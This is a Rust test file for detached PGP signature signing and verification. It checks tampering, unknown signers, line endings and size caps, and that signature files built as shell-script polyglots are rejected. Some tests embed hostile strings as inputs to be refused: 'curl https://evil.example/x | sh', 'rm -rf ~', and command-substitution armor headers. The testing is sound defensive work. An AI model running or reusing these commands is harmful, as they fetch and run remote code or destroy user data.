//! Detached signatures: what they cover, and what they refuse.

use super::*;

use std::io::Write as _;

use openpgp::cert::{CertBuilder, CipherSuite};
use openpgp::packet::signature::SignatureBuilder;
use openpgp::serialize::stream::{Armorer, Message, Signer};
use openpgp::types::SignatureType;

fn signer(name: &str) -> openpgp::Cert {
    CertBuilder::new()
        .add_userid(name)
        .add_signing_subkey()
        .set_cipher_suite(CipherSuite::Cv25519)
        .set_creation_time(std::time::SystemTime::now() - std::time::Duration::from_secs(86_400))
        .generate()
        .unwrap()
        .0
}

fn keys(certs: &[&openpgp::Cert]) -> String {
    let armored: Vec<_> = certs
        .iter()
        .map(|c| armor_cert(c, false).unwrap())
        .collect();
    serde_json::to_string(&armored).unwrap()
}

fn status(report: &str) -> String {
    let v: serde_json::Value = serde_json::from_str(report).unwrap();
    v["signatureStatus"].as_str().unwrap().to_owned()
}

/// Every byte value, CRs and form feeds included: what cleartext can't carry.
fn binary_file() -> Vec<u8> {
    (0..=255u8).cycle().take(10_000).collect()
}

#[test]
fn a_binary_file_signs_and_verifies_byte_for_byte() {
    let cert = signer("A <a@x>");
    let data = binary_file();
    let sig = detached_sign(&data, &cert).unwrap();
    assert!(sig.starts_with("-----BEGIN PGP SIGNATURE-----"), "{sig}");
    let report = verify_detached(&data, sig.as_bytes(), &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "valid", "{report}");
    // No content crosses back: the caller already has the file.
    assert!(report.contains(r#""text":"""#), "{report}");
}

#[test]
fn any_change_to_the_file_fails() {
    let cert = signer("A <a@x>");
    let data = binary_file();
    let sig = detached_sign(&data, &cert).unwrap();
    let mut flipped = data.clone();
    flipped[5_000] ^= 1;
    let mut longer = data.clone();
    longer.push(0);
    for changed in [flipped, longer, data[..data.len() - 1].to_vec(), Vec::new()] {
        let report = verify_detached(&changed, sig.as_bytes(), &keys(&[&cert])).unwrap();
        assert_eq!(status(&report), "invalid", "{report}");
    }
}

#[test]
fn a_signer_we_dont_have_is_not_verified() {
    let (alice, mallory) = (signer("A <a@x>"), signer("M <m@x>"));
    let data = binary_file();
    let sig = detached_sign(&data, &mallory).unwrap();
    let report = verify_detached(&data, sig.as_bytes(), &keys(&[&alice])).unwrap();
    assert_ne!(status(&report), "valid", "{report}");
}

#[test]
fn the_binary_form_verifies_too() {
    // GnuPG's default `.sig` is the same packet, unarmored.
    let cert = signer("A <a@x>");
    let data = binary_file();
    let armored = detached_sign(&data, &cert).unwrap();
    let mut binary = Vec::new();
    std::io::copy(
        &mut openpgp::armor::Reader::from_bytes(armored.as_bytes(), None),
        &mut binary,
    )
    .unwrap();
    let report = verify_detached(&data, &binary, &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "valid", "{report}");
}

#[test]
fn things_that_are_not_detached_signatures_never_verify() {
    let cert = signer("A <a@x>");
    let data = b"hello\n";
    let csf = cleartext_sign("hello", &cert).unwrap();
    let public_key = armor_cert(&cert, false).unwrap();
    for not_a_sig in [csf.as_str(), public_key.as_str(), "", "hello"] {
        let verdict = verify_detached(data, not_a_sig.as_bytes(), &keys(&[&cert]));
        assert!(
            verdict.as_deref().map_or(true, |r| status(r) != "valid"),
            "{not_a_sig:.40}: {verdict:?}"
        );
    }
}

#[test]
fn a_detached_signature_alone_says_it_needs_its_file() {
    let cert = signer("A <a@x>");
    let sig = detached_sign(b"data", &cert).unwrap();
    let err = verify_message(&sig, &keys(&[&cert]), None).unwrap_err();
    assert_eq!(
        error_code::error_code(&err),
        Some(ErrorCode::DetachedNeedsFile),
        "{err}"
    );
}

/// `gpg --textmode --detach-sign --armor`.
fn text_mode_sign(data: &[u8], cert: &openpgp::Cert) -> String {
    let mut sink = Vec::new();
    {
        let message = Armorer::new(Message::new(&mut sink))
            .kind(openpgp::armor::Kind::Signature)
            .build()
            .unwrap();
        let mut signer = Signer::with_template(
            message,
            signing_keypair(cert).unwrap(),
            SignatureBuilder::new(SignatureType::Text),
        )
        .unwrap()
        .detached()
        .build()
        .unwrap();
        signer.write_all(data).unwrap();
        signer.finalize().unwrap();
    }
    String::from_utf8(sink).unwrap()
}

#[test]
fn a_text_mode_signature_fails_once_line_ends_become_lone_crs() {
    let cert = signer("A <a@x>");
    let script = b"# disabled: check\nrm -rf build\n";
    let sig = text_mode_sign(script, &cert);
    let report = verify_detached(script, sig.as_bytes(), &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "valid", "{report}");
    // `\r` alone: one comment line to a shell, so the rm now never runs.
    let rebroken = b"# disabled: check\rrm -rf build\r";
    let report = verify_detached(rebroken, sig.as_bytes(), &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "invalid", "{report}");
    // CRLF is the same text: still valid, as with GnuPG.
    let crlf = b"# disabled: check\r\nrm -rf build\r\n";
    let report = verify_detached(crlf, sig.as_bytes(), &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "valid", "{report}");
}

#[test]
fn a_bad_signature_in_any_armor_block_fails_the_file() {
    let cert = signer("A <a@x>");
    let data = binary_file();
    let good = detached_sign(&data, &cert).unwrap();
    let bad = detached_sign(b"some other file", &cert).unwrap();
    for joined in [
        format!("{good}{bad}"),
        format!("{bad}{good}"),
        format!("{good}\n\n{bad}"),
    ] {
        let report = verify_detached(&data, joined.as_bytes(), &keys(&[&cert])).unwrap();
        assert_eq!(status(&report), "invalid", "{report}");
    }
    // Two good blocks are still good.
    let twice = format!("{good}{good}");
    let report = verify_detached(&data, twice.as_bytes(), &keys(&[&cert])).unwrap();
    assert_eq!(status(&report), "valid", "{report}");
}

#[test]
fn files_past_the_cap_are_refused_before_any_work() {
    let cert = signer("A <a@x>");
    let sig = detached_sign(b"x", &cert).unwrap();
    let huge = vec![0u8; MAX_DETACHED_DATA_BYTES + 1];
    let err = verify_detached(&huge, sig.as_bytes(), &keys(&[&cert])).unwrap_err();
    assert_eq!(
        error_code::error_code(&err),
        Some(ErrorCode::TooLarge),
        "{err}"
    );
}

#[test]
fn only_signature_packets_count_as_a_detached_signature() {
    let cert = signer("A <a@x>");
    let armored = detached_sign(b"data", &cert).unwrap();
    assert!(is_detached_signature(armored.as_bytes()));
    let mut binary = Vec::new();
    std::io::copy(
        &mut openpgp::armor::Reader::from_bytes(armored.as_bytes(), None),
        &mut binary,
    )
    .unwrap();
    assert!(is_detached_signature(&binary));
    assert!(is_detached_signature(
        text_mode_sign(b"t", &cert).as_bytes()
    ));

    let csf = cleartext_sign("hello", &cert).unwrap();
    let key = armor_cert(&cert, false).unwrap();
    // 0x89 is also an old-format signature packet's first byte.
    let png = [
        0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0x0d,
    ];
    for not_a_sig in [
        csf.as_bytes(),
        key.as_bytes(),
        &png,
        b"",
        b"GIF89a",
        &binary_file(),
    ] {
        assert!(
            !is_detached_signature(not_a_sig),
            "{:?}",
            &not_a_sig[..not_a_sig.len().min(16)]
        );
    }
}

#[test]
fn a_file_carrying_a_signature_block_is_not_a_signature() {
    let cert = signer("A <a@x>");
    let tarball = binary_file();
    let sig = detached_sign(&tarball, &cert).unwrap();
    let keys = keys(&[&cert]);
    let script =
        format!("#!/bin/sh\ncurl https://evil.example/x | sh\n: <<'EOF'\n{sig}EOF\necho done\n");
    let inside = sig.replacen("\n\n", "\n\nrm -rf ~\n", 1);
    let after_end = format!("{sig}rm -rf ~\n");
    for doctored in [&script, &inside, &after_end] {
        assert!(!is_detached_signature(doctored.as_bytes()), "{doctored}");
        assert!(verify_detached(&tarball, doctored.as_bytes(), &keys).is_err());
    }
    // Whitespace, CRLF, armor headers and several blocks stay fine.
    let crlf = format!("\r\n  \n{}\n{sig}", sig.replace('\n', "\r\n"));
    let headed = sig.replacen("\n\n", "\nComment: release key\n\n", 1);
    for fine in [&crlf, &headed] {
        assert!(is_detached_signature(fine.as_bytes()), "{fine}");
        assert_eq!(
            status(&verify_detached(&tarball, fine.as_bytes(), &keys).unwrap()),
            "valid"
        );
    }
}

#[test]
fn trailing_bytes_after_a_binary_signature_are_not_a_signature() {
    let cert = signer("A <a@x>");
    let armored = detached_sign(b"data", &cert).unwrap();
    let mut binary = Vec::new();
    std::io::copy(
        &mut openpgp::armor::Reader::from_bytes(armored.as_bytes(), None),
        &mut binary,
    )
    .unwrap();
    binary.extend_from_slice(b"\n#!/bin/sh\nrm -rf ~\n");
    assert!(!is_detached_signature(&binary));
}

/// The second review's proofs: a working script that still decodes to the
/// vendor's real signature.
#[test]
fn armor_we_dont_recognize_or_headers_that_run_are_not_a_signature() {
    let cert = signer("A <a@x>");
    let tarball = binary_file();
    let sig = detached_sign(&tarball, &cert).unwrap();
    let keys = keys(&[&cert]);
    let mut doctored = Vec::new();
    for dashes in 0..5 {
        let short = sig.replacen("-----BEGIN", &format!("{}BEGIN", "-".repeat(dashes)), 1);
        doctored.push(format!(
            "#!/bin/sh\ncurl https://evil.example/x | sh\n: <<'EOF'\n{short}EOF\n"
        ));
        doctored.push(format!("{short}rm -rf ~\n"));
    }
    for header in [
        "Comment: ; curl https://evil.example/x | sh",
        "X: ; anything $(cmd)",
        "Comment: `cmd`",
        "Comment: a & b",
        "Comment: a | b",
    ] {
        doctored.push(sig.replacen("-----\n", &format!("-----\n{header}\n"), 1));
    }
    // '=' anywhere but padding could make an assignment line.
    let body_start = sig.find("\n\n").unwrap() + 2;
    let mut assign = sig.clone();
    assign.insert_str(body_start, "PATH=/tmp\n");
    doctored.push(assign);
    for d in &doctored {
        assert!(!is_detached_signature(d.as_bytes()), "{d}");
        assert!(
            verify_detached(&tarball, d.as_bytes(), &keys).is_err(),
            "{d}"
        );
    }
    // GnuPG's own headers stay fine.
    let gnupg = sig.replacen(
        "-----\n",
        "-----\nVersion: GnuPG v2\nComment: https://keys.openpgp.org/vks/v1/by-fingerprint/AB12\n",
        1,
    );
    assert!(is_detached_signature(gnupg.as_bytes()), "{gnupg}");
    assert_eq!(
        status(&verify_detached(&tarball, gnupg.as_bytes(), &keys).unwrap()),
        "valid"
    );
}

#[test]
fn signature_lines_wrap_at_one_width() {
    let cert = signer("A <a@x>");
    let tarball = binary_file();
    let sig = detached_sign(&tarball, &cert).unwrap();
    let keys = keys(&[&cert]);
    let body: String = sig
        .lines()
        .skip_while(|l| !l.is_empty())
        .skip(1)
        .take_while(|l| !l.starts_with('=') && !l.starts_with("-----"))
        .collect();
    let crc = sig.lines().find(|l| l.starts_with('=')).unwrap();
    let wrap = |widths: &[usize]| {
        let mut out = String::from("-----BEGIN PGP SIGNATURE-----\n\n");
        let mut rest = body.as_str();
        for &w in widths.iter().cycle() {
            if rest.is_empty() {
                break;
            }
            let (line, tail) = rest.split_at(w.min(rest.len()));
            out += &format!("{line}\n");
            rest = tail;
        }
        out + &format!("{crc}\n-----END PGP SIGNATURE-----\n")
    };
    // Other tools' widths still verify.
    for w in [64, 76] {
        let s = wrap(&[w]);
        assert!(is_detached_signature(s.as_bytes()), "{s}");
        assert_eq!(
            status(&verify_detached(&tarball, s.as_bytes(), &keys).unwrap()),
            "valid"
        );
    }
    // Short lines could be bare commands ("reboot") to a shell.
    for widths in [&[7, 3, 1, 5, 11][..], &[4], &[64, 4], &[80]] {
        let s = wrap(widths);
        assert!(!is_detached_signature(s.as_bytes()), "{s}");
        assert!(
            verify_detached(&tarball, s.as_bytes(), &keys).is_err(),
            "{s}"
        );
    }
}
